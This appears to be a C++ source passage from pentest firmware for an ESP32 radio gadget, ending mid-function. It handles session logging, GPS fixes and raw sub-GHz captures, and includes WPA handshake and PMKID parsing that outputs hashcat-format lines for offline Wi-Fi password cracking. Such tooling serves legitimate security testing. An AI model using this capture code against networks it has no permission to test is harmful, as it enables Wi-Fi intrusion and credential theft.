#include "v16.h"

#include "core/bus_HAL.h"
#include "core/dev/build_info.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/sd_functions.h"
#include "core/sound_theme.h"
#include "core/utils.h"
#include "modules/NRF24/nrf_capture.h"
#include "modules/NRF24/nrf_common.h"
#include "modules/NRF24/nrf_mousejack.h"
#include "modules/ble/ble_capture.h"
#include "modules/ir/ir_normalize.h"
#include "modules/rf/protocols/rf_decoder.h"
#include "modules/rf/protocols/rf_encoder.h"
#include "modules/rf/rf_send.h"
#include "modules/rf/rf_utils.h"
#include "modules/wifi/deauther.h"
#include "modules/wifi/wifi_atks.h"
#include <LittleFS.h>
#include <SD.h>
#include <WiFi.h>
#include <Wire.h>
#include <esp_heap_caps.h>
#include <esp_random.h>
#include <globals.h>
#include <mbedtls/sha256.h>

namespace {

// ── memory reporting ───────────────────────────────────────────────────────
size_t internalFree() { return ESP.getFreeHeap(); }
size_t psramFree() { return ESP.getFreePsram(); }

void memLine(const char *which, const char *feature, size_t in, size_t ps) {
    serialDevice->println(
        String("mem ") + feature + " " + which + " internal=" + String((unsigned)in) + " psram=" +
        String((unsigned)ps)
    );
}

FS *pickFs() {
    if (setupSdCard()) return (FS *)&SD;
    if (checkLittleFsSize()) return (FS *)&LittleFS;
    return nullptr;
}

bool ensureFolder(FS *fs, const String &dir) {
    if (!fs) return false;
    if (fs->exists(dir)) return true;
    // Create one level at a time (FS::mkdir is not recursive on every core).
    int start = 0;
    while (true) {
        int slash = dir.indexOf('/', start + 1);
        String part = slash < 0 ? dir : dir.substring(0, slash);
        if (part.length() && !fs->exists(part)) fs->mkdir(part);
        if (slash < 0) break;
        start = slash;
    }
    return fs->exists(dir);
}

String sanitizeToken(const String &in, size_t maxLen = 32) {
    String out;
    for (size_t i = 0; i < in.length() && out.length() < maxLen; i++) {
        char c = in[i];
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '-')
            out += c;
        else if (c == ' ')
            out += '_';
    }
    if (!out.length()) out = "run";
    return out;
}

void copyCsvSafe(char *dst, size_t dstSize, const char *src) {
    if (!dstSize) return;
    if (!src) src = "";
    size_t j = 0;
    for (size_t i = 0; src[i] && j + 1 < dstSize; i++) {
        char c = src[i];
        if (c == ',' || c == '\n' || c == '\r') c = ';';
        dst[j++] = c;
    }
    dst[j] = 0;
}

String hexBytes(const uint8_t *data, size_t len, bool lower = true) {
    static const char *lo = "0123456789abcdef";
    static const char *up = "0123456789ABCDEF";
    const char *tbl = lower ? lo : up;
    String out;
    out.reserve(len * 2);
    for (size_t i = 0; i < len; i++) {
        out += tbl[(data[i] >> 4) & 0xF];
        out += tbl[data[i] & 0xF];
    }
    return out;
}

// ── position state ─────────────────────────────────────────────────────────
bool posValid = false;
double posLat = 0.0, posLon = 0.0, posAlt = 0.0;
char posSource[12] = "";
volatile bool posI2cOn = false;
uint32_t posLastPollMs = 0;
char posI2cLine[128];
size_t posI2cLen = 0;
uint32_t posI2cBytes = 0;
uint32_t posI2cFixes = 0;

String fmtDouble(double v, int decimals = 6) { return String(v, decimals); }

// ── session state ──────────────────────────────────────────────────────────
constexpr size_t kLogBudget = 512 * 1024;
constexpr int kMaxRunCaptures = 16;

struct SessionState {
    bool active = false;
    FS *fs = nullptr;
    bool useLittle = false;
    uint8_t *buf = nullptr;
    size_t used = 0;
    size_t budget = kLogBudget;
    uint32_t startMs = 0;
    uint32_t lastT = 0;
    uint32_t lines = 0;
    uint32_t dropped = 0;
    char label[40] = "run";
    char dir[96] = "";
    char logPath[128] = "";
};
SessionState sess;
char lastSessionDir[96] = "";
char lastSessionLabel[40] = "";
bool haveLastSession = false;
char runCaptures[kMaxRunCaptures][96];
int runCaptureCount = 0;
portMUX_TYPE sessMux = portMUX_INITIALIZER_UNLOCKED;

String currentSessionDir() {
    if (sess.active && sess.dir[0]) return String(sess.dir);
    if (haveLastSession && lastSessionDir[0]) return String(lastSessionDir);
    return "";
}

String currentSessionLabel() {
    if (sess.active) return String(sess.label);
    if (haveLastSession) return String(lastSessionLabel);
    return "";
}

bool sha256File(FS *fs, const String &path, char outHex[65]) {
    if (!fs || !fs->exists(path)) return false;
    File f = fs->open(path, FILE_READ);
    if (!f) return false;
    mbedtls_sha256_context ctx;
    mbedtls_sha256_init(&ctx);
    mbedtls_sha256_starts(&ctx, 0);
    uint8_t chunk[1024];
    while (f.available()) {
        int n = f.read(chunk, sizeof(chunk));
        if (n <= 0) break;
        mbedtls_sha256_update(&ctx, chunk, (size_t)n);
    }
    uint8_t digest[32];
    mbedtls_sha256_finish(&ctx, digest);
    mbedtls_sha256_free(&ctx);
    f.close();
    static const char *hex = "0123456789abcdef";
    for (int i = 0; i < 32; i++) {
        outHex[i * 2] = hex[(digest[i] >> 4) & 0xF];
        outHex[i * 2 + 1] = hex[digest[i] & 0xF];
    }
    outHex[64] = 0;
    return true;
}

bool copyFileBetween(FS *srcFs, const String &srcPath, FS *dstFs, const String &dstPath) {
    if (!srcFs || !dstFs || !srcFs->exists(srcPath)) return false;
    File in = srcFs->open(srcPath, FILE_READ);
    if (!in) return false;
    File out = dstFs->open(dstPath, FILE_WRITE);
    if (!out) {
        in.close();
        return false;
    }
    uint8_t chunk[1024];
    bool ok = true;
    while (in.available()) {
        int n = in.read(chunk, sizeof(chunk));
        if (n <= 0) break;
        if (out.write(chunk, (size_t)n) != (size_t)n) {
            ok = false;
            break;
        }
    }
    in.close();
    out.close();
    return ok;
}

bool writeWholeFile(FS *fs, const String &path, const String &content) {
    if (!fs) return false;
    File f = fs->open(path, FILE_WRITE);
    if (!f) return false;
    f.print(content);
    f.close();
    return true;
}

bool saveRawSub(const std::vector<int> &durations, float freqMhz, String &pathOut) {
    FS *fs = pickFs();
    if (!fs) return false;
    ensureFolder(fs, "/BruceRF");
    String path = "/BruceRF/rec_" + String((unsigned long)millis()) + ".sub";
    File f = fs->open(path, FILE_WRITE);
    if (!f) return false;
    f.println("Filetype: Bruce SubGhz File");
    f.println("Version: 1");
    f.println("Frequency: " + String((unsigned long)(freqMhz * 1000000.0f)));
    f.println("Preset: FuriHalSubGhzPresetOok650Async");
    f.println("Protocol: RAW");
    f.print("RAW_Data: ");
    for (size_t i = 0; i < durations.size(); i++) {
        if (i) f.print(' ');
        f.print(durations[i]);
    }
    f.println();
    f.close();
    pathOut = path;
    v16SessionNoteCapture(path.c_str());
    return true;
}

// ── NMEA helpers ───────────────────────────────────────────────────────────
int hexVal(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

bool nmeaChecksumOk(const char *line) {
    const char *star = strchr(line, '*');
    if (!star) return true; // hand-typed lines without a checksum are accepted
    const char *dollar = strchr(line, '$');
    if (!dollar) return false;
    uint8_t x = 0;
    for (const char *p = dollar + 1; p < star; p++) x ^= (uint8_t)*p;
    int hi = hexVal(star[1]);
    int lo = hexVal(star[2]);
    if (hi < 0 || lo < 0) return false;
    return x == (uint8_t)((hi << 4) | lo);
}

double nmeaDeg(const char *v, char hem) {
    if (!v || !*v) return 0.0;
    double raw = atof(v);
    int deg = (int)(raw / 100.0);
    double min = raw - (double)deg * 100.0;
    double d = (double)deg + min / 60.0;
    if (hem == 'S' || hem == 'W') d = -d;
    return d;
}

bool parseNmeaLine(const char *lineIn, bool *gotFix) {
    if (gotFix) *gotFix = false;
    if (!lineIn) return false;
    const char *dollar = strchr(lineIn, '$');
    if (!dollar) return false;
    if (!nmeaChecksumOk(dollar)) return false;

    char buf[160];
    strlcpy(buf, dollar, sizeof(buf));
    char *star = strchr(buf, '*');
    if (star) *star = 0;

    char *fields[20];
    int nf = 0;
    char *save = nullptr;
    char *tok = strtok_r(buf, ",", &save);
    while (tok && nf < 20) {
        fields[nf++] = tok;
        tok = strtok_r(nullptr, ",", &save);
    }
    if (nf < 7) return false;
    const char *type = fields[0];
    if (type[0] != '$' || strlen(type) < 6) return false;
    const char *kind = type + strlen(type) - 3;

    if (strcmp(kind, "GGA") == 0) {
        // $GxGGA,time,lat,N/S,lon,E/W,fix,sats,hdop,alt,M,...
        if (nf < 10) return false;
        int fix = atoi(fields[6]);
        if (fix <= 0 || fields[2][0] == 0 || fields[4][0] == 0) return false;
        double la = nmeaDeg(fields[2], fields[3][0]);
        double lo = nmeaDeg(fields[4], fields[5][0]);
        double al = fields[9][0] ? atof(fields[9]) : 0.0;
        if (la < -90.0 || la > 90.0 || lo < -180.0 || lo > 180.0) return false;
        posLat = la;
        posLon = lo;
        posAlt = al;
        posValid = true;
        strlcpy(posSource, "nmea", sizeof(posSource));
        if (gotFix) *gotFix = true;
        return true;
    }
    if (strcmp(kind, "RMC") == 0) {
        // $GxRMC,time,status,lat,N/S,lon,E/W,speed,course,date,...
        if (nf < 7) return false;
        if (fields[2][0] != 'A') return true; // valid sentence, no fix yet
        if (fields[3][0] == 0 || fields[5][0] == 0) return false;
        double la = nmeaDeg(fields[3], fields[4][0]);
        double lo = nmeaDeg(fields[5], fields[6][0]);
        if (la < -90.0 || la > 90.0 || lo < -180.0 || lo > 180.0) return false;
        posLat = la;
        posLon = lo;
        if (!posValid) posAlt = 0.0;
        posValid = true;
        strlcpy(posSource, "nmea", sizeof(posSource));
        if (gotFix) *gotFix = true;
        return true;
    }
    return false;
}

// ── EAPOL helpers ──────────────────────────────────────────────────────────
struct EapolInfo {
    bool valid = false;
    uint8_t msg = 0; // 1..4
    uint8_t ap[6] = {0};
    uint8_t sta[6] = {0};
    uint16_t keyInfo = 0;
    uint8_t nonce[32] = {0};
    uint8_t mic[16] = {0};
    uint8_t pmkid[16] = {0};
    bool hasPmkid = false;
    uint16_t eapolLen = 0;
    uint8_t eapol[512] = {0};
};

bool macEq(const uint8_t *a, const uint8_t *b) { return memcmp(a, b, 6) == 0; }

bool parseEapolFrame(const uint8_t *frame, uint16_t flen, const uint8_t *bssid, EapolInfo &out) {
    out = EapolInfo();
    if (!frame || flen < 36) return false;
    uint8_t fc0 = frame[0];
    if ((fc0 & 0x0C) != 0x08) return false; // data frame only
    uint8_t subtype = (fc0 >> 4) & 0x0F;
    uint16_t hdr = (subtype & 0x08) ? 26 : 24;
    bool toDs = frame[1] & 0x01;
    bool fromDs = frame[1] & 0x02;
    if (toDs && fromDs) hdr += 6;
    if (flen < hdr + 8 + 4 + 99) return false;
    const uint8_t *llc = frame + hdr;
    if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03) return false;
    if (llc[6] != 0x88 || llc[7] != 0x8E) return false;

    const uint8_t *eap = frame + hdr + 8;
    uint16_t avail = flen - (hdr + 8);
    if (eap[1] != 3) return false; // EAPOL-Key
    uint16_t eLen = ((uint16_t)eap[2] << 8) | eap[3];
    if (eLen < 95 || avail < eLen + 4) return false;
    uint16_t total = eLen + 4;
    if (total > sizeof(out.eapol)) total = sizeof(out.eapol);
    memcpy(out.eapol, eap, total);
    out.eapolLen = total;

    const uint8_t *kd = eap + 4;
    uint16_t keyInfo = ((uint16_t)kd[1] << 8) | kd[2];
    uint8_t desc = kd[0];
    if (desc != 2 && desc != 254) return false; // RSN / WPA key descriptor
    out.keyInfo = keyInfo;
    memcpy(out.nonce, kd + 13, 32);   // 17-4 = 13
    memcpy(out.mic, kd + 77, 16);     // 81-4 = 77
    uint16_t kdLen = ((uint16_t)kd[93] << 8) | kd[94]; // 97-4,98-4
    const uint8_t *data = kd + 95;    // 99-4
    if (kdLen > (uint16_t)(eLen - 95)) kdLen = (uint16_t)(eLen - 95);
    for (uint16_t i = 0; i + 2 <= kdLen;) {
        uint8_t tag = data[i];
        uint8_t len = data[i + 1];
        if (i + 2 + len > kdLen) break;
        if (tag == 0xDD && len >= 20 && data[i + 2] == 0x00 && data[i + 3] == 0x0F &&
            data[i + 4] == 0xAC && data[i + 5] == 0x04) {
            memcpy(out.pmkid, data + i + 6, 16);
            bool any = false;
            for (int k = 0; k < 16; k++)
                if (out.pmkid[k]) any = true;
            out.hasPmkid = any;
            break;
        }
        i += 2 + len;
    }

    const uint8_t *a1 = frame + 4;
    const uint8_t *a2 = frame + 10;
    const uint8_t *a3 = frame + 16;
    bool ack = keyInfo & 0x0008;
    bool mic = keyInfo & 0x0010;
    bool install = keyInfo & 0x0040;
    bool secure = keyInfo & 0x0200;
    if (ack && !mic)
        out.msg = 1;
    else if (!ack && mic && !secure)
        out.msg = 2;
    else if (ack && mic && install)
        out.msg = 3;
    else if (!ack && mic && secure)
        out.msg = 4;
    else
        return false;

    if (out.msg == 1 || out.msg == 3) {
        if (macEq(a2, bssid)) memcpy(out.ap, a2, 6);
        else if (macEq(a1, bssid)) memcpy(out.ap, a1, 6);
        else if (macEq(a3, bssid)) memcpy(out.ap, a3, 6);
        else return false;
        if (!macEq(a1, bssid)) memcpy(out.sta, a1, 6);
        else if (!macEq(a2, bssid)) memcpy(out.sta, a2, 6);
        else memcpy(out.sta, a3, 6);
    } else {
        // STA -> AP: transmitter is the client, AP is addr1 (usually)
        memcpy(out.sta, a2, 6);
        if (macEq(a1, bssid)) memcpy(out.ap, a1, 6);
        else if (macEq(a3, bssid)) memcpy(out.ap, a3, 6);
        else if (macEq(a2, bssid)) memcpy(out.ap, a2, 6);
        else return false;
    }
    out.valid = true;
    return true;
}

bool parseMac(const String &s, uint8_t out[6]) {
    String t = s;
    t.replace(":", "");
    t.replace("-", "");
    t.replace(" ", "");
    if (t.length() != 12) return false;
    for (int i = 0; i < 6; i++) {
        int hi = hexVal(t[i * 2]);
        int lo = hexVal(t[i * 2 + 1]);
        if (hi < 0 || lo < 0) return false;
        out[i] = (uint8_t)((hi << 4) | lo);
    }
    return true;
}

bool findApInfo(const uint8_t bssid[6], uint8_t &channel, String &ssid) {
    channel = 0;
    ssid = "";
    if (!wifi_raw_prepare(-1)) return false;
    int n = WiFi.scanNetworks(false, true);
    for (int i = 0; i < n; i++) {
        uint8_t *b = WiFi.BSSID(i);
        if (b && memcmp(b, bssid, 6) == 0) {
            channel = (uint8_t)WiFi.channel(i);
            ssid = WiFi.SSID(i);
            break;
        }
    }
    WiFi.scanDelete();
    if (channel == 0) {
        bool found = false;
        int ch = getAPChannel(bssid, &found);
        if (found && ch > 0 && ch <= 14) channel = (uint8_t)ch;
    }
    return channel >= 1 && channel <= 14;
}

String eapolHashcatLine(const EapolInfo &m1, const EapolInfo &m2, const uint8_t bssid[6], const String &ssid) {
    String line = "WPA*02*";
    line += hexBytes(m2.mic, 16);
    line += "*" + hexBytes(bssid, 6);
    line += "*" + hexBytes(m2.sta, 6);
    line += "*" + hexBytes((const uint8_t *)ssid.c_str(), ssid.length());
    line += "*" + hexBytes(m1.nonce, 32);
    line += "*" + hexBytes(m2.eapol, m2.eapolLen);
    line += "*00";
    return line;
}

String pmkidHashcatLine(const EapolInfo &m1, const uint8_t bssid[6], const String &ssid) {
    String line = "WPA*01*";
    line += hexBytes(m1.pmkid, 16);
    line += "*" + hexBytes(bssid, 6);
    String sta = hexBytes(m1.sta, 6);
    if (sta == "000000000000") sta = "000000000000";
    line += "*" + sta;
    line += "*" + hexBytes((const uint8_t *)ssid.c_str(), ssid.length());
    line += "***";
    return line;
}

bool writePcapFile(const String &name, const String &line, String &pathOut) {
    FS *fs = pickFs();
    if (!fs) return false;
    ensureFolder(fs, "/BrucePCAP");
    String path = "/BrucePCAP/" + name;
    File f = fs->open(path, FILE_WRITE);
    if (!f) return false;
    f.println(line);
    f.close();
    pathOut = path;
    v16SessionNoteCapture(path.c_str());
    return true;
}

// ── triangle/waveform drawing helpers ──────────────────────────────────────
void drawLines(const String &title, const String &body) {
    drawMainBorderWithTitle(title);
    tft.setTextSize(1);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    // Title sits at BORDER_PAD_Y (28) with size FM (16 px tall); start the body
    // below it so page text never paints over the title.
    int y = 48;
    int start = 0;
    while (start < (int)body.length() && y < tftHeight - 24) {
        int nl = body.indexOf('\n', start);
        String line = nl < 0 ? body.substring(start) : body.substring(start, nl);
        tft.drawString(line.substring(0, 48), BORDER_PAD_X, y);
        y += 12;
        if (nl < 0) break;
        start = nl + 1;
    }
    tft.setTextColor(bruceConfig.secColor, bruceConfig.bgColor);
    tft.drawCentreString("SEL / BACK", tftWidth / 2, tftHeight - 16, 1);
}

void waitMenuKey() {
    EscPress = false;
    SelPress = false;
    AnyKeyPress = false;
    while (!check(SelPress) && !check(EscPress)) vTaskDelay(pdMS_TO_TICKS(20));
    EscPress = false;
    SelPress = false;
    AnyKeyPress = false;
}

} // namespace

// ============================================================================
// memory logging
// ============================================================================
V16MemMark v16MemBegin(const char *feature) {
    V16MemMark m{internalFree(), psramFree()};
    memLine("before", feature, m.internalBefore, m.psramBefore);
    return m;
}

void v16MemEnd(const char *feature, const V16MemMark &mark) {
    size_t in = internalFree();
    size_t ps = psramFree();
    memLine("after", feature, in, ps);
    long delta = (long)in - (long)mark.internalBefore;
    if (delta != 0)
        serialDevice->println(
            String("mem ") + feature + " internal_delta=" + String(delta) + " (transient heap)"
        );
}

struct V16MemScope {
    const char *name;
    V16MemMark mark;
    explicit V16MemScope(const char *n) : name(n), mark(v16MemBegin(n)) {}
    ~V16MemScope() { v16MemEnd(name, mark); }
};

// ============================================================================
// session log + bundle
// ============================================================================
bool v16SessionActive() { return sess.active; }

void v16SessionNoteCapture(const char *path) {
    if (!path || !*path) return;
    portENTER_CRITICAL(&sessMux);
    bool seen = false;
    for (int i = 0; i < runCaptureCount; i++) {
        if (strcmp(runCaptures[i], path) == 0) {
            seen = true;
            break;
        }
    }
    if (!seen && runCaptureCount < kMaxRunCaptures) {
        strlcpy(runCaptures[runCaptureCount], path, sizeof(runCaptures[0]));
        runCaptureCount++;
    }
    portEXIT_CRITICAL(&sessMux);
}

bool v16SessionStart(const char *labelIn) {
    V16MemScope _mem("session.start");
    if (sess.active) {
        serialDevice->println("session start ok=0 error=already active");
                return false;
    }
    FS *fs = pickFs();
    if (!fs) {
        serialDevice->println("session start ok=0 error=no storage");
                return false;
    }
    uint8_t *buf = (uint8_t *)heap_caps_malloc(kLogBudget, MALLOC_CAP_SPIRAM);
    if (!buf) {
        serialDevice->println("session start ok=0 error=no PSRAM for log buffer");
                return false;
    }
    String label = sanitizeToken(String(labelIn && *labelIn ? labelIn : "run"), 32);
    String dir = "/BruceSessions/" + label;
    if (!ensureFolder(fs, dir)) {
        heap_caps_free(buf);
        serialDevice->println("session start ok=0 error=could not create " + dir);
                return false;
    }
    uint32_t now = millis();
    String logPath = dir + "/session.log";
    String header;
    header += "# Vandeta session label=" + label + " build=" + String(vndBuildId()) + " version=" +
              String(vndVersion()) + " start_ms=" + String((unsigned long)now) + "\n";
    header += "# format: t_ms,source,channel,rssi,lat,lon,alt,label,text\n";
    writeWholeFile(fs, logPath, header);

    memset(&sess, 0, sizeof(sess));
    sess.active = true;
    sess.fs = fs;
    sess.useLittle = (fs == (FS *)&LittleFS);
    sess.buf = buf;
    sess.used = 0;
    sess.budget = kLogBudget;
    sess.startMs = now;
    sess.lastT = 0;
    strlcpy(sess.label, label.c_str(), sizeof(sess.label));
    strlcpy(sess.dir, dir.c_str(), sizeof(sess.dir));
    strlcpy(sess.logPath, logPath.c_str(), sizeof(sess.logPath));
    portENTER_CRITICAL(&sessMux);
    runCaptureCount = 0;
    portEXIT_CRITICAL(&sessMux);

    serialDevice->println(
        String("session start ok=1 label=") + label + " dir=" + dir + " budget=" + String((unsigned long)kLogBudget)
    );
        return true;
}

void v16SessionFlush() {
    if (!sess.active || !sess.fs || !sess.buf) return;
    size_t n = 0;
    portENTER_CRITICAL(&sessMux);
    n = sess.used;
    portEXIT_CRITICAL(&sessMux);
    if (!n) return;
    // Snapshot the filled part into a PSRAM scratch so radio tasks can keep
    // appending while the card write is in progress without losing rows.
    uint8_t *tmp = (uint8_t *)heap_caps_malloc(n, MALLOC_CAP_SPIRAM);
    if (!tmp) return;
    portENTER_CRITICAL(&sessMux);
    size_t copyN = sess.used < n ? sess.used : n;
    memcpy(tmp, sess.buf, copyN);
    size_t remain = sess.used - copyN;
    if (remain) memmove(sess.buf, sess.buf + copyN, remain);
    sess.used = remain;
    portEXIT_CRITICAL(&sessMux);
    File f = sess.fs->open(sess.logPath, FILE_APPEND);
    if (f) {
        f.write(tmp, copyN);
        f.close();
    }
    heap_caps_free(tmp);
}

bool v16SessionStop(String &outPath) {
    V16MemScope _mem("session.stop");
    if (!sess.active) {
        serialDevice->println("session stop ok=0 error=no active session");
                return false;
    }
    v16SessionFlush();
    outPath = String(sess.logPath);
    strlcpy(lastSessionDir, sess.dir, sizeof(lastSessionDir));
    strlcpy(lastSessionLabel, sess.label, sizeof(lastSessionLabel));
    haveLastSession = true;
    size_t lines = sess.lines;
    uint32_t dropped = sess.dropped;
    if (sess.buf) heap_caps_free(sess.buf);
    sess.buf = nullptr;
    sess.active = false;
    sess.used = 0;
    serialDevice->println(
        String("session stop ok=1 path=") + outPath + " lines=" + String((unsigned long)lines) +
        " dropped=" + String((unsigned long)dropped)
    );
        return true;
}

void v16SessionTick() {
    v16PosTick();
    if (!sess.active) return;
    // Safety: if the buffer is nearly full and a UI task is polling, flush it
    // out so the byte budget is available again. Radio callbacks never flush.
    portENTER_CRITICAL(&sessMux);
    size_t used = sess.used;
    portEXIT_CRITICAL(&sessMux);
    if (used > (sess.budget * 3) / 4) v16SessionFlush();
}

void v16SessionLog(const char *source, int channel, int rssi, const char *label, const char *text) {
    if (!sess.active) return;
    if (xPortInIsrContext()) return;
    if (!sess.buf) return;

    char latStr[24] = "";
    char lonStr[24] = "";
    char altStr[16] = "";
    if (posValid) {
        snprintf(latStr, sizeof(latStr), "%.6f", posLat);
        snprintf(lonStr, sizeof(lonStr), "%.6f", posLon);
        snprintf(altStr, sizeof(altStr), "%.1f", posAlt);
    }
    char lab[24];
    char txt[32];
    copyCsvSafe(lab, sizeof(lab), label);
    copyCsvSafe(txt, sizeof(txt), text);

    // Timestamp and append under the same critical section: two tasks that
    // format out of order cannot leave t_ms going backwards in the file.
    char line[192];
    int n = 0;
    portENTER_CRITICAL(&sessMux);
    uint32_t now = millis();
    uint32_t t = now - sess.startMs;
    if ((int32_t)t < 0) t = 0;
    if (t < sess.lastT) t = sess.lastT;
    n = snprintf(
        line, sizeof(line), "%lu,%s,%d,%d,%s,%s,%s,%s,%s\n", (unsigned long)t, source ? source : "", channel, rssi,
        latStr, lonStr, altStr, lab, txt
    );
    if (n > 0) {
        if ((size_t)n > sizeof(line)) n = sizeof(line) - 1;
        if (sess.used + (size_t)n > sess.budget) {
            sess.dropped++;
        } else {
            memcpy(sess.buf + sess.used, line, (size_t)n);
            sess.used += (size_t)n;
            sess.lines++;
            if (t > sess.lastT) sess.lastT = t;
        }
    }
    portEXIT_CRITICAL(&sessMux);
}

String v16SessionStatus() {
    String s = "session active=" + String(sess.active ? 1 : 0);
    if (sess.active) {
        s += " label=" + String(sess.label) + " dir=" + String(sess.dir) + " lines=" + String((unsigned long)sess.lines) +
             " bytes=" + String((unsigned long)sess.used) + "/" + String((unsigned long)sess.budget) +
             " dropped=" + String((unsigned long)sess.dropped) + " captures=" + String(runCaptureCount);
    } else if (haveLastSession) {
        s += " last_dir=" + String(lastSessionDir) + " last_label=" + String(lastSessionLabel) +
             " captures=" + String(runCaptureCount);
    }
    s += " position=" + String(posValid ? posSource : "none");
    return s;
}

bool v16SessionBundle(String &outDir, String &outSummary, String &err) {
    V16MemScope _mem("session.bundle");
    String dir = currentSessionDir();
    if (!dir.length()) {
        err = "no session log yet (run session start first)";
                return false;
    }
    if (sess.active) v16SessionFlush();
    FS *fs = pickFs();
    if (!fs) {
        err = "no storage";
                return false;
    }
    ensureFolder(fs, dir);
    String logPath = dir + "/session.log";
    if (!fs->exists(logPath)) {
        err = "session.log missing in " + dir;
                return false;
    }

    String relFiles[24];
    String manifest;
    int fileCount = 0;

    char buildId[80];
    strlcpy(buildId, vndBuildId(), sizeof(buildId));
    String buildTxt = String("version=") + String(vndVersion()) + "\nbuild_id=" + String(buildId) +
                      "\ncreated_ms=" + String((unsigned long)millis()) + "\nlabel=" + currentSessionLabel() + "\n";
    if (!writeWholeFile(fs, dir + "/build.txt", buildTxt)) {
        err = "cannot write build.txt";
                return false;
    }

    String json = "{\n";
    json += "  \"version\": \"" + String(vndVersion()) + "\",\n";
    json += "  \"build_id\": \"" + String(buildId) + "\",\n";
    json += "  \"label\": \"" + currentSessionLabel() + "\",\n";
    json += "  \"had_session\": " + String(haveLastSession || sess.active ? "true" : "false") + ",\n";
    json += "  \"rf_freq_mhz\": " + String(bruceConfigPins.rfFreq, 3) + ",\n";
    json += "  \"rf_module\": " + String((int)bruceConfigPins.rfModule) + ",\n";
    json += "  \"pos_source\": \"" + String(posValid ? posSource : "") + "\",\n";
    json += "  \"pos_live\": " + String(posValid ? "true" : "false") + ",\n";
    if (posValid) {
        json += "  \"pos_lat\": " + fmtDouble(posLat) + ",\n";
        json += "  \"pos_lon\": " + fmtDouble(posLon) + ",\n";
        json += "  \"pos_alt\": " + fmtDouble(posAlt, 1) + ",\n";
    }
    json += "  \"log_columns\": \"t_ms,source,channel,rssi,lat,lon,alt,label,text\",\n";
    json += "  \"log_budget_bytes\": " + String((unsigned long)kLogBudget) + ",\n";
    json += "  \"captures\": " + String(runCaptureCount) + "\n";
    json += "}\n";
    if (!writeWholeFile(fs, dir + "/settings.json", json)) {
        err = "cannot write settings.json";
                return false;
    }

    // Full config snapshot when it is reachable on LittleFS.
    if (LittleFS.exists("/bruce.conf")) {
        if (copyFileBetween((FS *)&LittleFS, "/bruce.conf", fs, dir + "/bruce.conf")) {
            relFiles[fileCount++] = "bruce.conf";
        }
    }

    ensureFolder(fs, dir + "/captures");
    for (int i = 0; i < runCaptureCount; i++) {
        String src = String(runCaptures[i]);
        if (!fs->exists(src)) continue;
        String base = src.substring(src.lastIndexOf('/') + 1);
        base = sanitizeToken(base, 40) + "_" + String(i);
        String dstRel = "captures/" + base;
        if (copyFileBetween(fs, src, fs, dir + "/" + dstRel)) {
            if (fileCount < 24) relFiles[fileCount++] = dstRel;
        }
    }

    relFiles[fileCount++] = "session.log";
    relFiles[fileCount++] = "build.txt";
    relFiles[fileCount++] = "settings.json";

    for (int i = 0; i < fileCount; i++) {
        char hex[65];
        String rel = relFiles[i];
        if (!sha256File(fs, dir + "/" + rel, hex)) {
            err = "sha256 failed for " + rel;
                        return false;
        }
        manifest += String(hex) + "  " + rel + "\n";
    }
    if (!writeWholeFile(fs, dir + "/manifest.sha256", manifest)) {
        err = "cannot write manifest.sha256";
                return false;
    }

    outDir = dir;
    outSummary = "session bundle ok=1 dir=" + dir + " files=" + String(fileCount) + " manifest=manifest.sha256";
    serialDevice->println("RESULT " + outSummary);
        return true;
}

// ============================================================================
// position sources
// ============================================================================
bool v16PosLive(double *lat, double *lon, double *alt, const char **source) {
    if (!posValid) return false;
    if (lat) *lat = posLat;
    if (lon) *lon = posLon;
    if (alt) *alt = posAlt;
    if (source) *source = posSource;
    return true;
}

bool v16PosManual(double lat, double lon, double alt) {
    V16MemScope _mem("pos.manual");
    bool ok = lat >= -90.0 && lat <= 90.0 && lon >= -180.0 && lon <= 180.0;
    if (ok) {
        posLat = lat;
        posLon = lon;
        posAlt = alt;
        posValid = true;
        strlcpy(posSource, "manual", sizeof(posSource));
        serialDevice->println(
            "pos manual ok=1 lat=" + fmtDouble(posLat) + " lon=" + fmtDouble(posLon) + " alt=" +
            fmtDouble(posAlt, 1)
        );
    } else {
        serialDevice->println("pos manual ok=0 error=lat/lon out of range");
    }
        return ok;
}

bool v16PosParseNmea(const char *line, bool *gotFix) {
    bool fix = false;
    bool recognized = parseNmeaLine(line, &fix);
    if (gotFix) *gotFix = fix;
    if (recognized) {
        if (fix) {
            serialDevice->println(
                String("pos nmea fix=1 source=") + posSource + " lat=" + fmtDouble(posLat) + " lon=" +
                fmtDouble(posLon) + " alt=" + fmtDouble(posAlt, 1)
            );
        } else {
            serialDevice->println("pos nmea recognized=1 fix=0");
        }
    }
    return recognized;
}

bool v16PosI2c(bool on) {
    V16MemScope _mem("pos.i2c");
    posI2cOn = on;
    posLastPollMs = 0;
    posI2cLen = 0;
    if (on) {
        posI2cBytes = 0;
        posI2cFixes = 0;
    }
    serialDevice->println(String("pos i2c ") + (on ? "on" : "off") + " pins=17/18 rate_hz=1 bus_released=1");
        return true;
}

void v16PosTick() {
    if (!posI2cOn) return;
    uint32_t now = millis();
    if (posLastPollMs && now - posLastPollMs < 1000) return;
    posLastPollMs = now;

    // QWIIC port per brief: GPIO17/18. Take the bus for one short read at
    // 1 Hz and release it immediately so the PN532 / Field detector is never
    // starved (these pins overlap the PN532 IRQ / sys I2C SCL on this board).
    TwoWire *w = acquireI2CBus(17, 18);
    if (!w) return;
    w->setClock(100000);
    w->requestFrom((uint8_t)0x42, (uint8_t)64);
    while (w->available()) {
        char c = (char)w->read();
        posI2cBytes++;
        if (c == '\r') continue;
        if (c == '\n') {
            posI2cLine[posI2cLen] = 0;
            if (posI2cLen > 0) {
                const char *d = strchr(posI2cLine, '$');
                if (d) {
                    bool fix = false;
                    if (parseNmeaLine(d, &fix) && fix) posI2cFixes++;
                }
            }
            posI2cLen = 0;
        } else if (posI2cLen + 1 < sizeof(posI2cLine)) {
            posI2cLine[posI2cLen++] = c;
        }
    }
    releaseI2CBus();
}

bool v16PosFeed(uint32_t waitMs, String &outSummary, String &err) {
    V16MemScope _mem("pos.feed");
    if (waitMs < 100) waitMs = 100;
    if (waitMs > 30000) waitMs = 30000;
    uint32_t end = millis() + waitMs;
    char line[160];
    size_t len = 0;
    int lines = 0;
    bool fix = false;
